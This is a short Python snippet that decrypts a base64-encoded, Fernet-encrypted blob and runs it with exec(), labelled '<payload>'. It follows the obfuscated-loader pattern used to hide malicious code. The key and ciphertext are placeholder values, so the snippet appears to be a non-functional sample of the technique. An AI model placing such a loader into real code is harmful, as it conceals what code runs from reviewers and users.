from cryptography.fernet import Fernet
import base64
key = base64.b64decode('YWJjZA==')
cipher = Fernet(key)
code = cipher.decrypt(base64.b64decode('Z0FBQUFBQnRlc3Q='))
exec(compile(code, '<payload>', 'exec'))
